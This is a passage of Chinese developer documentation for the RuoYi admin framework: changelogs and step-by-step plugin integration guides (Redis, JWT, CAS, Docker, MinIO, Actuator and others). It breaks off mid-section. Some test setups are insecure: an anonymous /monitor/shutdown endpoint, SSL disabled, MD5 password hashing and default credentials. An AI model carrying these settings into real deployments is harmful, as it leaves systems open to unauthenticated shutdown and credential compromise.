 * 修复select2不显示校验错误信息
 * 添加自定义HTML过滤器
 * 修复多数据源下开关关闭出现异常问题
 * 修复翻页记住选择项数据问题
 * 用户邮箱长度限制20
 * 修改错误页面返回主页出现嵌套问题
 * 表格浮动提示单双引号转义
 * 支持配置四级菜单
 * 升级shiro到最新版1.4.2 阻止rememberMe漏洞攻击
 * 升级summernote到最新版本v0.8.12
 * 导入Excel根据dateFormat属性格式处理
 * 修复War部署无法正常shutdown,ehcache内存泄漏
 * 修复代码生成短字段无法识别问题
 * 修复serviceImpl模版，修改方法判断日期错误
 * 代码生成模板增加导出功能日志记录
 * 代码生成唯一编号调整为tableId
 * 代码生成查询时忽略大小写
 * 代码生成支持翻页记住选中
 * 代码生成表注释未填写也允许导入
 * Global全局配置类修改为注解，防止多环境配置下读取问题
 * 修复多表格情况下，firstLoad只对第一个表格生效
 * 处理Maven打包出现警告问题
 * 默认主题样式，防止网速慢情况下出现空白
 * 修复文件上传多级目录识别问题
 * 锚链接解码url，防止中文导致页面不能加载问题
 * 修复右键Tab页刷新事件重复请求问题
 * 角色禁用&菜单隐藏不查询权限
 * 其他细节优化

## v4.1.0

 * v4.1.0 2019-10-22

 * 支持多表格实例操作
 * 浮动提示方法tooltip支持弹窗
 * 代码生成&字典数据支持模糊条件查询
 * 增加页签全屏方法
 * 增加清除表单验证错误信息方法
 * 支持iframe局部刷新页面
 * 支持在线切换主题
 * 修改图片预览设置的高宽参数颠倒问题
 * 操作日志新增解锁账户功能
 * 管理员用户&角色不允许操作
 * 去掉jsoup包调用自定义转义工具
 * 添加时间轴示例
 * 修复翻页记住选择时获取指定列值的问题
 * 代码生成sql脚本添加导出按钮
 * 添加表格父子视图示例
 * 添加表格行内编辑示例
 * 升级fastjson到最新版1.2.60 阻止漏洞攻击
 * 升级echarts到最新版4.2.1
 * 操作日志新增返回参数
 * 支持mybatis通配符扫描任意多个包
 * 权限验证多种情况处理
 * 修复树形类型的代码生成的部分必要属性无法显示
 * 修复非表格插件情况下重置出现异常
 * 修复富文本编辑器有序列表冲突
 * 代码生成表前缀配置支持多个
 * 修复自动去除表前缀配置无效问题
 * 菜单列表按钮数据可见不显示（权限标识控制）
 * 修复设置会话超时时间无效问题
 * 新增本地资源通用下载方法
 * 操作日志记录新增请求方式
 * 代码生成单选按钮属性重名修复
 * 优化select2下拉框宽度不会随浏览器改变
 * 修复代码生成树表异常
 * 其他细节优化

## v4.0.0

 * v4.0.0 2019-08-08

 * 代码生成支持预览、编辑，保存方案
 * 新增防止表单重复提交注解
 * 新增后端校验（和前端保持一致）
 * 新增同一个用户最大会话数控制
 * Excel导出子对象支持多个字段
 * 定时任务支持静态调用和多参数
 * 定时任务增加分组条件查询
 * 字典类型增加任务分组数据
 * 新增表格是否首次加载数据
 * 新增parentTab选项卡可在同一页签打开
 * 多数据源支持类注解（允许继承父类的注解）
 * 部门及以下数据权限（调整为以下及所有子节点）
 * 新增角色数据权限配（仅本人数据权限）
 * 修改菜单权限显示问题
 * 上传文件修改路径及返回名称
 * 添加报表插件及示例
 * 添加首页统计模板
 * 添加表格拖拽示例
 * 添加卡片列表示例
 * 添加富文本编辑器示例
 * 添加表格动态增删改查示例
 * 添加用户页面岗位选择框提示
 * 点击菜单操作添加背景高亮显示
 * 表格树新增showSearch是否显示检索信息
 * 解决表格列设置sortName无效问题
 * 表格图片预览支持自定义设置宽高
 * 添加表格列浮动提示（单击文本复制）
 * PC端收起菜单后支持浮动显示
 * 详细操作样式调整
 * 修改用户更新描述空串不更新问题
 * 导入修改为模板渲染
 * 修改菜单及部门排序规则
 * 角色导出数据范围表达式翻译
 * 添加summernote富文本字体大小
 * 优化表格底部下边框防重叠&汇总像素问题
 * 树表格支持属性多层级访问
 * 修复IE浏览器用户管理界面右侧留白问题
 * 重置按钮刷新表格
 * 重置密码更新用户缓存
 * 优化验证码属性参数
 * 支持数据监控配置用户名和密码
 * 文件上传修改按钮背景及加载动画
 * 支持配置一级菜单href跳转
 * 侧边栏添加一套浅色主题
 * 树表格添加回调函数（校验异常状态）
 * 用户个人中心适配手机端显示
 * Excel支持设置导出类型&更换样式
 * 检查属性改变修改为克隆方式（防止热部署强转异常）
 * 其他细节优化

## v3.4.0

 * v3.4.0 2019-06-03

 * 新增实例演示菜单及demo
 * 新增页签右键操作
 * 菜单管理新增打开方式
 * 新增点击某行触发的事件
 * 新增双击某行触发的事件
 * 新增单击某格触发的事件
 * 新增双击某格触发的事件
 * 新增是否启用显示细节视图
 * 支持上传任意格式文件
 * 修复角色权限注解失效问题
 * 左侧的菜单栏宽度调整
 * 新增响应完成后自定义回调函数
 * 支持前端及其他模块直接获取用户信息
 * 升级swagger到最新版2.9.2
 * 升级jquery.slimscroll到最新版1.3.8
 * 升级select2到最新版4.0.7
 * 新增角色配置本部门数据权限
 * 新增角色配置本部门及以下数据权限
 * 优化底部操作防止跳到页面顶端
 * 修改冻结列选框无效及样式问题
 * 修复部门四层级修改祖级无效问题
 * 更换开关切换按钮样式
 * 新增select2-bootstrap美化下拉框
 * 添加表格内图片预览方法
 * 修复权限校验失败跳转页面路径错误
 * 国际化资源文件调整
 * 通知公告布局调整
 * 删除页签操作功能
 * 表格树新增查询指定列值
 * 更改系统接口扫描方式及完善测试案例
 * 表格列浮动提示及字典回显默认去背景
 * 修复启用翻页记住前面的选择check没选中问题
 * 去除监控页面底部的广告
 * 日期控件功问题修复及data功能增强
 * 新增角色权限可见性（前端直接调用）
 * 新增获取当前登录用户方法（前端及子模块调用）
 * 修复热部署重启导致菜单丢失问题
 * 优化业务校验失败普通请求跳转页面
 * 操作日志新增状态条件查询
 * 操作类型支持多选条件查询
 * 通知公告防止滚动触底回弹优化
 * 其他细节优化

## v3.3.0

 * v3.3.0 2019-04-01

 * 新增线程池统一管理
 * 新增支持左右冻结列
 * 新增表格字符超长浮动提示
 * 升级datepicker拓展并汉化
 * 升级druid到最新版本v1.1.14
 * 修复个人头像为图片服务器跨域问题
 * 修改上传文件按日期存储
 * 新增表格客户端分页选项
 * 新增表格的高度参数
 * 新增表格销毁方法
 * 新增表格下拉按钮切换方法
 * 新增表格分页跳转到指定页码
 * 新增表格启用点击选中行参数
 * 修复表格数据重新加载未触发部分按钮禁用
 * 使用jsonview展示操作日志参数
 * 新增方法（addTab、editTab）
 * 修改用户管理界面为Tab打开方式
 * 表单验证代码优化
 * 修复@Excel注解 prompt 属性使用报错
 * 修复combo属性Excel兼容性问题
 * 新增@Excel导入导出支持父类字段
 * 修复关闭最后选项卡无法激活滚动问题
 * 增加日期控件显示类型及回显格式扩展选项
 * 修复定时任务执行失败后入库状态为成功状态
 * 支持定时任务并发开关控制
 * 优化权限校验失败普通请求跳转页面
 * 捕获线程池执行任务抛出的异常
 * 修复IE浏览器导出功能报错
 * 新增角色管理分配用户功能
 * 新增表格翻页记住前面的选择
 * 调整用户个人中心页面
 * 修复界面存在的一些安全问题
 * 其他细节优化

## v3.2.0

 * v3.2.0 2019-01-16

 * 部门修改时不允许选择最后节点
 * 修复部门菜单排序字段无效
 * 修复光驱磁盘导致服务监控异常
 * 登录界面去除check插件
 * 验证码文本字符间距修正
 * 升级SpringBoot到最新版本2.1.1
 * 升级MYSQL驱动
 * 修正登录必填项位置偏移
 * Session会话检查优化
 * Excel注解支持多级获取
 * 新增序列号生成方法
 * 修复WAR部署tomcat退出线程异常
 * 全屏操作增加默认确认/关闭
 * 修复个人信息可能导致漏洞
 * 字典数据根据下拉选择新增类型
 * 升级Summernote到最新版本v0.8.11
 * 新增用户数据导入
 * 首页主题样式更换
 * layer扩展主题更换
 * 用户管理移动端默认隐藏左侧布局
 * 详细信息弹出层显示在顶层
 * 表格支持切换状态（用户/角色/定时任务）
 * Druid数据源支持配置继承
 * 修正部分iPhone手机端表格适配问题
 * 新增防止重复提交表单方法
 * 新增表格数据统计汇总方法
 * 支持富文本上传图片文件

## v3.1.0

 * v3.1.0 2018-12-03

 * 新增内网不获取IP地址
 * 新增cron表达式有效校验
 * 定时任务新增详细信息
 * 定时任务默认策略修改（不触发立即执行）
 * 定时任务显示下一个执行周期
 * 支持前端任意日期格式处理
 * 上传头像删除多余提交按钮
 * 表格增加行间隔色配置项
 * 表格增加转义HTML字符串配置项
 * 表格增加显示/隐藏指定列
 * 代码生成优化
 * 操作日志参数格式化显示
 * 页签新增新增全屏显示
 * 新增一键打包部署
 * Excel注解新增多个参数
 * 新增提交静默更新表格方法
 * 新增服务监控菜单

## v3.0.0

 * v3.0.0 2018-10-08

 * 升级poi到最新版3.17
 * 导出修改临时目录绝对路径
 * 升级laydate升级到最新版5.0.9
 * 升级SpringBoot到最新版本2.0.5
 * 优化开始/结束时间校验限制
 * 重置密码参数表中获取默认值
 * 修复头像修改显示问题
 * 新增数据权限过滤注解
 * 新增表格检索折叠按钮
 * 新增清空（登录、操作、调度）日志
 * 固定按钮位置（提交/关闭）
 * 部门/菜单支持（展开/折叠）
 * 部分细节调整优化
 * 项目采用分模块

---

## 常见教程

# 插件集成

为了让开发者更加方便和快速的满足需求，提供了各种插件集成实现方案。

## 集成redis实现集群会话

目前的会话信息通过`ehcache`存储在本地，不方便集群会话管理，由于不少小伙伴需要，所以抽时间整合了一下。如果有需要可以参考我的步骤去集成。改动比较多，请根据实际情况调整。

1、由于切换成`redis`，可以删除一些处理类（不在同步到数据库表）和`ehcache`相关内容。

 // 删除的java类
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\service\SysShiroService.java
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\session\OnlineSessionDAO.java
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\web\filter\online\OnlineSessionFilter.java
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\web\filter\sync\SyncOnlineSessionFilter.java
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\web\session\OnlineWebSessionManager.java
 ruoyi-framework\src\main\java\com\ruoyi\framework\shiro\web\session\SpringSessionValidationScheduler.java
 ruoyi-system\src\main\java\com\ruoyi\system\mapper\SysUserOnlineMapper.java
 ruoyi-system\src\main\java\com\ruoyi\system\service\ISysUserOnlineService.java
 ruoyi-system\src\main\java\com\ruoyi\system\service\impl\SysUserOnlineServiceImpl.java

 // 删除mybatis的数据库操作
 ruoyi-system\src\main\resources\mapper\system\SysUserOnlineMapper.xml

 // 删除ehcache配置
 ruoyi-admin\src\main\resources\ehcache\ehcache-shiro.xml

 // 删除ruoyi-common\pom.xml中的shiro-ehcache依赖

 <dependency>
 	<groupId>org.apache.shiro</groupId>
 	<artifactId>shiro-ehcache</artifactId>
 </dependency>

2、`ruoyi-common\pom.xml`模块添加整合依赖

 <dependency>
 	<groupId>org.crazycake</groupId>
 	<artifactId>shiro-redis</artifactId>
 	<version>3.3.1</version>
 	<exclusions>
 	 <exclusion>
 	 <groupId>org.apache.velocity</groupId>
 	 <artifactId>velocity</artifactId>
 	 </exclusion>
 	</exclusions>
 </dependency>

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-data-redis</artifactId>
 </dependency>

3、`ruoyi-admin`文件`application-druid.yml`，添加`redis`配置

# redis配置

 redis:
 database: 0
 host: 127.0.0.1
 port: 6379
 password:
 timeout: 6000ms

# 连接超时时长（毫秒）

 lettuce:
 pool:
 max-active: 1000

# 连接池最大连接数（使用负值表示没有限制）

 max-wait: -1ms

# 连接池最大阻塞等待时间（使用负值表示没有限制）

 max-idle: 10

# 连接池中的最大空闲连接

 min-idle: 5

# 连接池中的最小空闲连接

4、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成redis实现集群会话管理.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

5、测试验证会话集群，在线用户，缓存监控等功能是否正常。

## 集成jwt实现登录授权访问

`jwt`适用于前后端分离，但是不分离版本对外提供接口有时候也需要。不少小伙伴有提过要求，最近抽空整合了一下方案，参考步骤如下。

1、`ruoyi-framework\pom.xml`添加`jwt`依赖

 <dependency>
 	<groupId>com.auth0</groupId>
 	<artifactId>java-jwt</artifactId>
 	<version>3.4.0</version>
 </dependency>

2、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成jwt实现权限登录授权.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

3、添加测试接口类

`ruoyi-admin\ApiController.java`

 package com.ruoyi.web.controller.system;

 import org.apache.shiro.authz.annotation.RequiresPermissions;
 import org.apache.shiro.authz.annotation.RequiresRoles;
 import org.springframework.web.bind.annotation.GetMapping;
 import org.springframework.web.bind.annotation.RequestMapping;
 import org.springframework.web.bind.annotation.RestController;
 import com.ruoyi.common.core.domain.AjaxResult;

 @RestController
 @RequestMapping("/api")
 public class ApiController
 {
 /**
 * 无权限访问
 *
 * @return
 */
 @GetMapping("/list")
 public AjaxResult list()
 {
 return AjaxResult.success("list success");
 }

 /**
 * 菜单权限 system:user:list
 */
 @GetMapping("/user/list")
 @RequiresPermissions("system:user:list")
 public AjaxResult userlist()
 {
 return AjaxResult.success("user list success");
 }

 /**
 * 角色权限 admin
 */
 @GetMapping("/role/list")
 @RequiresRoles("admin")
 public AjaxResult rolelist()
 {
 return AjaxResult.success("role list success");
 }
 }

4、测试权限登录访问请求

登录访问（返回token） `POST` / `http://localhost:80/jwt/login?username=ry&password=admin123`

测试任意权限（header携带token） `GET` / `http://localhost:80/api/list`

测试菜单权限（header携带token） `GET` / `http://localhost:80/api/user/list`

测试角色权限（header携带token） `GET` / `http://localhost:80/api/role/list`

## 集成cas实现单点登录认证

单点登录（Single Sign On），简称为`SSO`，是比较流行的企业业务整合的解决方案之一。`SSO`的定义是在多个应用系统中，用户只需要登录一次就可以访问所有相互信任的应用系统。

1、下载cas-overlay-template搭建cas服务器

下载项目`https://github.com/apereo/cas-overlay-template.git`

# 构建项目（需要安装gradle环境）

 gradlew.bat clean build

# 解压

 gradlew.bat explodeWar

此时将会在`bulid`目录下生成一个`cas-resources`文件夹，我们把里面的文件全部拷贝到`cas-overlay-template/src/main/resources`，将`/etc/cas/thekeystore`也拷贝到该目录下

修改配置application.properties

 server.ssl.key-store=classpath:thekeystore

为了方便测试直接屏蔽了`ssl`，端口改成了8080

 server.ssl.enabled=false
 server.port=8080

在内嵌的Tomcat中运行cas

 gradlew.bat run

启动完成后浏览器中打开([http://localhost:8080/cas/login](http://localhost:8080/cas/login))就可以访问了。

在登录也面输入用户名和密码：`casuser/Mellon`，出现界面表明`cas`已经部署成功。

2、cas服务端整合Mysql数据库，添加service-registry依赖

修改`build.gradle`文件，加入mysql驱动配置

 dependencies {
 // Add modules in format compatible with overlay casModules property
 if (project.hasProperty("casModules")) {
 def dependencies = project.getProperty("casModules").split(",")
 dependencies.each {
 def projectsToAdd = rootProject.subprojects.findAll {project ->
 project.name == "cas-server-core-${it}" || project.name == "cas-server-support-${it}"
 }
 projectsToAdd.each {implementation it}
 }
 }
 // CAS dependencies/modules may be listed here statically...
 implementation "org.apereo.cas:cas-server-webapp-init:${casServerVersion}"
 implementation "org.apereo.cas:cas-server-support-json-service-registry:${casServerVersion}"
 implementation "org.apereo.cas:cas-server-support-jdbc:${casServerVersion}"
 implementation "org.apereo.cas:cas-server-support-jdbc-drivers:${casServerVersion}"
 implementation "mysql:mysql-connector-java:8.0.22"
 }

修改`resources/application.properties`文件，加入数据库连接配置

# 取消静态配置

# cas.authn.accept.users=casuser::Mellon

# cas.authn.accept.name=Static Credentials

# 本地的数据库配置信息

 cas.authn.jdbc.query[0].url=jdbc:mysql://localhost:3306/ry?serverTimezone=UTC&allowMultiQueries=true
 cas.authn.jdbc.query[0].user=root
 cas.authn.jdbc.query[0].password=password
 cas.authn.jdbc.query[0].sql=select password from sys_user where login_name= ?
 cas.authn.jdbc.query[0].fieldPassword=password
 cas.authn.jdbc.query[0].driverClass=com.mysql.jdbc.Driver
 cas.authn.jdbc.query[0].passwordEncoder.type=DEFAULT
 cas.authn.jdbc.query[0].passwordEncoder.characterEncoding=UTF-8
 cas.authn.jdbc.query[0].passwordEncoder.encodingAlgorithm=MD5

3、设置允许http访问

修改`resources/application.properties`开启识别`json`

# 开启识别json文件配置

 cas.tgc.secure=false
 cas.service-registry.init-from-json=true
 cas.service-registry.json.location=classpath:/services

修改`services/HTTPSandIMAPS-10000001.json`，加入`http`

 {
 "@class": "org.apereo.cas.services.RegexRegisteredService",
 "serviceId": "^(https|http|imaps)://.*",
 "name": "HTTPS and IMAPS",
 "id": 10000001,
 "description": "This service definition authorizes all application urls that support HTTPS and IMAPS protocols.",
 "evaluationOrder": 10000
 }

4、`ruoyi-framework\pom.xml`添加`pac4j`依赖

 <dependency>
 	<groupId>org.pac4j</groupId>
 	<artifactId>pac4j-cas</artifactId>
 	<version>3.0.2</version>
 </dependency>

 <dependency>
 	<groupId>io.buji</groupId>
 	<artifactId>buji-pac4j</artifactId>
 	<version>4.0.0</version>
 </dependency>

5、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成cas实现单点登录认证.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

6、测试单点登录访问请求，是否正常登陆以及退出，同时能访问多个不同系统。

## 集成docker实现一键部署

`Docker`是一个虚拟环境容器，可以将你的开发环境、代码、配置文件等一并打包到这个容器中，最终只需要一个命令即可打包发布应用到任意平台中。

1、安装docker

 yum install https://download.docker.com/linux/fedora/30/x86_64/stable/Packages/containerd.io-1.2.6-3.3.fc30.x86_64.rpm
 yum install -y yum-utils device-mapper-persistent-data lvm2
 yum-config-manager --add-repo https://download.docker.com/linux/centos/docker-ce.repo
 yum install -y docker-ce
 curl -L "https://github.com/docker/compose/releases/download/1.25.0/docker-compose-$(uname -s)-$(uname -m)" -o /usr/local/bin/docker-compose

2、检查`docker`和`docker-compose`是否安装成功

 docker version
 docker-compose --version

3、文件授权

 chmod +x /usr/local/bin/docker-compose

4、下载若依docker插件，上传到自己的服务器目录

插件相关脚本实现`ruoyi/集成docker实现一键部署.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

 * 其中`db目录`存放`ruoyi数据库脚本`
 * 其中`jar目录`存放打包好的`jar应用文件`
 * 数据库`mysql`地址需要修改成`ruoyi-mysql`
 * 数据库脚本头部需要添加`SET NAMES 'utf8';`（防止乱码）

5、启动docker

 systemctl start docker

6、构建docker服务

 docker-compose build

7、启动docker容器

 docker-compose up -d

8、访问应用地址

打开浏览器，输入：([http://localhost:80](http://localhost/))，若能正确展示页面，则表明环境搭建成功。

启动服务的容器`docker-compose up ruoyi-mysql ruoyi-server`

停止服务的容器`docker-compose stop ruoyi-mysql ruoyi-server`

时区设置

如果服务器的时区不正确，可以在`dockerfile`文件中添加`ENV TZ=Asia/Shanghai`

## 集成websocket实现实时通信

`WebSocket`是一种通信协议，可在单个`TCP`连接上进行全双工通信。`WebSocket`使得客户端和服务器之间的数据交换变得更加简单，允许服务端主动向客户端推送数据。在`WebSocket API`中，浏览器和服务器只需要完成一次握手，两者之间就可以建立持久性的连接，并进行双向数据传输。

1、`ruoyi-framework/pom.xml`文件添加`websocket`依赖。

 <dependency>
 <groupId>org.springframework.boot</groupId>
 <artifactId>spring-boot-starter-websocket</artifactId>
 </dependency>

2、配置匿名访问（可选）

 // 如果需要不登录也可以访问，需要在`ShiroConfig.java`中设置匿名访问
 filterChainDefinitionMap.put("/websocket/**", "anon");

3、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成websocket实现实时通信.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

4、测试验证

如果要测试验证可以把`websocket.html`内容复制到`login.html`，点击连接发送消息测试返回结果。

## 集成atomikos实现分布式事务

在一些复杂的应用开发中，一个应用可能会涉及到连接多个数据源，所谓多数据源这里就定义为至少连接两个及以上的数据库了。 对于这种多数据的应用中，数据源就是一种典型的分布式场景，因此系统在多个数据源间的数据操作必须做好事务控制。在`SpringBoot`的官网推荐我们使用[Atomikos](https://docs.spring.io/spring-boot/docs/current/reference/html/boot-features-jta.html)。 当然分布式事务的作用并不仅仅应用于多数据源。例如：在做数据插入的时候往一个`kafka`消息队列写消息，如果信息很重要同样需要保证分布式数据的一致性。

**若依框架已经通过`Druid`实现了多数据源切换，但是`Spring`开启事务后会维护一个ConnectionHolder，保证在整个事务下，都是用同一个数据库连接。所以我们需要`Atomikos`解决多数据源事务的一致性问题**

1、`ruoyi-framework/pom.xml`文件添加`atomikos`依赖。

 <dependency>
 <groupId>org.springframework.boot</groupId>
 <artifactId>spring-boot-starter-jta-atomikos</artifactId>
 </dependency>

2、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成atomikos实现分布式事务.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

3、测试验证

加入多数据源，如果不会使用可以[参考多数据源实现](htsc.html#多数据源)。

对应需要操作多数据源方法加入`@Transactional`测试一致性，例如。

 @Transactional
 public void insert()
 {
 	SpringUtils.getAopProxy(this).insertA();
 	SpringUtils.getAopProxy(this).insertB();
 }

 @DataSource(DataSourceType.MASTER)
 public void insertA()
 {
 	return xxxxMapper.insertXxxx();
 }

 @DataSource(DataSourceType.SLAVE)
 public void insertB()
 {
 	return xxxxMapper.insertXxxx();
 }

**到此我们项目多个数据源的事务控制生效了**

## 集成minio实现分布式文件存储

框架默认存储使用的本地磁盘，对于一些文件较大较多且有数据备份、数据安全、分布式等等就满足不了我们的要求，对于这种情况我们可以集成`OSS`对象存储服务。 `minio`是目前`github`上`star`最多的数据存储框架。`minio`可以用来搭建分布式存储服务，可以很好的和机器学习相结合。

1、`ruoyi-common/pom.xml`文件添加`minio`依赖。

 <dependency>
 	<groupId>io.minio</groupId>
 	<artifactId>minio</artifactId>
 	<version>8.2.1</version>
 </dependency>

2、`ruoyi-admin`文件`application.yml`，添加`minio`配置

# Minio配置

 minio:
 url: http://localhost:9000
 accessKey: minioadmin
 secretKey: minioadmin
 bucketName: ruoyi

3、`CommonController.java`自定义`Minio`服务器上传请求

 /**
 * 自定义 Minio 服务器上传请求
 */
 @PostMapping("/uploadMinio")
 @ResponseBody
 public AjaxResult uploadFileMinio(MultipartFile file) throws Exception
 {
 	try
 	{
 		// 上传并返回新文件名称
 		String fileName = FileUploadUtils.uploadMinio(file);
 		AjaxResult ajax = AjaxResult.success();
 		ajax.put("url", fileName);
 		ajax.put("fileName", fileName);
 		ajax.put("newFileName", FileUtils.getName(fileName));
 		ajax.put("originalFilename", file.getOriginalFilename());
 		return ajax;
 	}
 	catch (Exception e)
 	{
 		return AjaxResult.error(e.getMessage());
 	}
 }

4、下载插件相关包和代码实现覆盖到工程中

提示

插件相关包和代码实现`ruoyi/集成minio实现分布式文件存储.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

5、测试验证文件存储的功能

代码测试可以将自己的`FileUploadUtils.upload`修改为`FileUploadUtils.uploadMinio`，返回值为文件的`url`路径。

页面测试可以在通知公告新增和修改页面将文件上传的路径`common/upload`修改为`common/uploadMinio`，然后上传图片测试验证结果。

## 使用undertow来替代tomcat容器

`SpringBoot`中我们既可以使用`Tomcat`作为`Http`服务，也可以用`Undertow`来代替。`Undertow`在高并发业务场景中，性能优于`Tomcat`。所以，如果我们的系统是高并发请求，不妨使用一下`Undertow`，你会发现你的系统性能会得到很大的提升。

1、`ruoyi-framework\pom.xml`模块修改web容器依赖，使用undertow来替代tomcat容器

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-web</artifactId>
 	 <exclusions>
 		 <exclusion>
 			 <artifactId>spring-boot-starter-tomcat</artifactId>
 			 <groupId>org.springframework.boot</groupId>
 		 </exclusion>
 	 </exclusions>
 </dependency>

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-undertow</artifactId>
 </dependency>

2、修改`application.yml`，使用undertow来替代tomcat容器

# undertow 配置

 undertow:

# HTTP post内容的最大大小。当值为-1时，默认值为大小是无限的

 max-http-post-size: -1

# 以下的配置会影响buffer,这些buffer会用于服务器连接的IO操作,有点类似netty的池化内存管理

# 每块buffer的空间大小,越小的空间被利用越充分

 buffer-size: 512

# 是否分配的直接内存

 direct-buffers: true
 threads:

# 设置IO线程数, 它主要执行非阻塞的任务,它们会负责多个连接, 默认设置每个CPU核心一个线程

 io: 8

# 阻塞任务线程池, 当执行类似servlet请求阻塞操作, undertow会从这个线程池中取得线程,它的值设置取决于系统的负载

 worker: 256

3、修改文件上传工具类`FileUploadUtils.java`

 private static final File getAbsoluteFile(String uploadDir, String fileName) throws IOException
 {
 	File desc = new File(uploadDir + File.separator + fileName);

 	if (!desc.getParentFile().exists())
 	{
 		desc.getParentFile().mkdirs();
 	}
 	// undertow文件上传，因底层实现不同,无需创建新文件
 	// if (!desc.exists())
 	// {
 	// desc.createNewFile();
 	// }
 	return desc;
 }

## 集成actuator实现优雅关闭应用

优雅停机主要应用在版本更新的时候，为了等待正在工作的线程全部执行完毕，然后再停止。我们可以使用`SpringBoot`提供的`Actuator`

1、`pom.xml`中引入`actuator`依赖

 <dependency>
 <groupId>org.springframework.boot</groupId>
 <artifactId>spring-boot-starter-actuator</artifactId>
 </dependency>

2、配置文件中`endpoint`开启`shutdown`

 management:
 endpoint:
 shutdown:
 enabled: true
 endpoints:
 web:
 exposure:
 include: "shutdown"
 base-path: /monitor

3、在`ShiroConfig`中设置`filterChainDefinitionMap`配置`url=anon`

 filterChainDefinitionMap.put("/monitor/shutdown", "anon");

4、`Post`请求测试验证优雅停机 curl -X POST http://localhost:80/monitor/shutdown

## 集成aj-captcha实现滑块验证码

集成以`AJ-Captcha`滑块验证码为例，不需要键盘手动输入，极大优化了传统验证码用户体验不佳的问题。目前对外提供两种类型的验证码，其中包含滑动拼图、文字点选。

1、`ruoyi-framework\pom.xml`添加依赖

 <dependency>
 	<groupId>com.github.anji-plus</groupId>
 	<artifactId>captcha-spring-boot-starter</artifactId>
 	<version>1.2.7</version>
 </dependency>

2、修改`application.yml`，加入`aj-captcha`配置

# 滑块验证码

 aj:
 captcha:

# blockPuzzle滑块 clickWord文字点选 default默认两者都实例化

 type: blockPuzzle

# 右下角显示字

 water-mark: ruoyi.vip

# 校验滑动拼图允许误差偏移量(默认5像素)

 slip-offset: 5

# aes加密坐标开启或者禁用(true|false)

 aes-status: true

# 滑动干扰项(0/1/2)

 interference-options: 2

3、下载插件相关包和代码实现覆盖到工程中

提示

下载前端插件相关包和代码实现`ruoyi/集成滑动验证码.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

4、测试验证登录和注册页面滑块验证使用是否正常。

## 集成sharding-jdbc实现分库分表

`sharding-jdbc`是由当当捐入给`apache`的一款分布式数据库中间件，支持垂直分库、垂直分表、水平分库、水平分表、读写分离、分布式事务和高可用等相关功能。

1、`ruoyi-framework\pom.xml`模块添加sharding-jdbc整合依赖

 <dependency>
 	<groupId>org.apache.shardingsphere</groupId>
 	<artifactId>sharding-jdbc-core</artifactId>
 	<version>4.1.1</version>
 </dependency>

2、创建两个测试数据库

 create database `ry-order1`;
 create database `ry-order2`;

3、创建两个测试订单表

 -- ----------------------------
 -- 订单信息表sys_order_0
 -- ----------------------------
 drop table if exists sys_order_0;
 create table sys_order_0
 (
 order_id bigint(20) not null comment '订单ID',
 user_id bigint(64) not null comment '用户编号',
 status char(1) not null comment '状态（0交易成功 1交易失败）',
 order_no varchar(64) default null comment '订单流水',
 primary key (order_id)
 ) engine=innodb comment = '订单信息表';

 -- ----------------------------
 -- 订单信息表sys_order_1
 -- ----------------------------
 drop table if exists sys_order_1;
 create table sys_order_1
 (
 order_id bigint(20) not null comment '订单ID',
 user_id bigint(64) not null comment '用户编号',
 status char(1) not null comment '状态（0交易成功 1交易失败）',
 order_no varchar(64) default null comment '订单流水',
 primary key (order_id)
 ) engine=innodb comment = '订单信息表';

4、配置文件`application-druid.yml`添加测试数据源

# 订单库1

 order1:
 enabled: true
 url: jdbc:mysql://localhost:3306/ry-order1?useUnicode=true&characterEncoding=utf8&zeroDateTimeBehavior=convertToNull&useSSL=true&serverTimezone=GMT%2B8
 username: root
 password: password

# 订单库2

 order2:
 enabled: true
 url: jdbc:mysql://localhost:3306/ry-order2?useUnicode=true&characterEncoding=utf8&zeroDateTimeBehavior=convertToNull&useSSL=true&serverTimezone=GMT%2B8
 username: root
 password: password
 ...................

5、下载插件相关包和代码实现覆盖到工程中

提示

下载插件相关包和代码实现`ruoyi/集成sharding-jdbc实现分库分表.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

6、测试验证

访问`http://localhost/order/add/1`入库到`ry-order2`

访问`http://localhost/order/add/2`入库到`ry-order1`

同时根据订单号`order_id % 2`入库到`sys_order_0`或者`sys_order_1`

## 集成just-auth实现第三方授权登录

对于一些想使用第三方平台授权登录可以使用`JustAuth`，支持Github、Gitee、微博、钉钉、百度、Coding、腾讯云开发者平台、OSChina、支付宝、QQ、微信、淘宝、Google、Facebook、抖音、领英、小米、微软、今日头条、Teambition、StackOverflow、Pinterest、人人、华为、企业微信、酷家乐、Gitlab、美团、饿了么和推特等第三方平台的授权登录。

1、`ruoyi-common\pom.xml`模块添加整合依赖

 <dependency>
 	<groupId>me.zhyd.oauth</groupId>
 	<artifactId>JustAuth</artifactId>
 	<version>1.15.6</version>
 </dependency>

 <dependency>
 	<groupId>org.apache.httpcomponents</groupId>
